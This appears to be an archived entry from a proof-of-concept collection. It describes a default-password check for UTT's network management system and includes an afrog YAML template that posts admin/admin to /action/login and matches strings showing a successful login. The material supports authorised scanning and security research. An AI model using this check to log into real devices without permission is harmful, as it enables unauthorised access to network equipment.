---
title: 'utt-default-password: utt-default-password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: utt-default-password
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/utt-default-password.yaml
biupoc_url: https://poc.biu.life/ti/21dnx2WKdJBAGfBSNcPXQ2qmaA1cybxkF9yuApx6Tw4HzRdSzhNIDLX8k7Qo_MxE6Q
references:
- https://router-network.com/utt-router-login
- https://www.hardreset.info/devices/utt/utt-ac650w/faq/default-password/default-password/
- https://github.com/emadshanab/goby-poc/blob/main/UTT-Net-Management-System-default-password-CNVD-2021-23505.json
- https://router-network.com/utt/ac650w
- https://en.ipshu.com/router-brand/UTT
- https://www.router-reset.com/default-password-ip-list/UTT
- https://www.ddosi.org/afrog/
- https://www.cleancss.com/router-default/UTT/AC650W
---

# utt-default-password: utt-default-password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/21dnx2WKdJBAGfBSNcPXQ2qmaA1cybxkF9yuApx6Tw4HzRdSzhNIDLX8k7Qo_MxE6Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：utt-default-password
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="UTT-安全网络管理系统"

## PoC

```yaml
id: utt-default-password

info:
  name: utt-default-password
  author: zan8in
  severity: high
  verified: true
  description: |-
    app="UTT-安全网络管理系统"
  tags: utt,default-login
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /action/login
      body: username=admin&password=admin
    expression: response.status == 200 && response.body.bcontains(b"var time=0;") && response.body.bcontains(b"var leftPwdNums=0;")
expression: r0()
```

独立文件：[`pocs/2025/2025_utt-default-password-utt-default-password.yaml`](../../pocs/2025/2025_utt-default-password-utt-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/utt-default-password.yaml
- https://router-network.com/utt-router-login
- https://www.hardreset.info/devices/utt/utt-ac650w/faq/default-password/default-password/
- https://github.com/emadshanab/goby-poc/blob/main/UTT-Net-Management-System-default-password-CNVD-2021-23505.json
- https://router-network.com/utt/ac650w
- https://en.ipshu.com/router-brand/UTT
- https://www.router-reset.com/default-password-ip-list/UTT
- https://www.ddosi.org/afrog/
- https://www.cleancss.com/router-default/UTT/AC650W
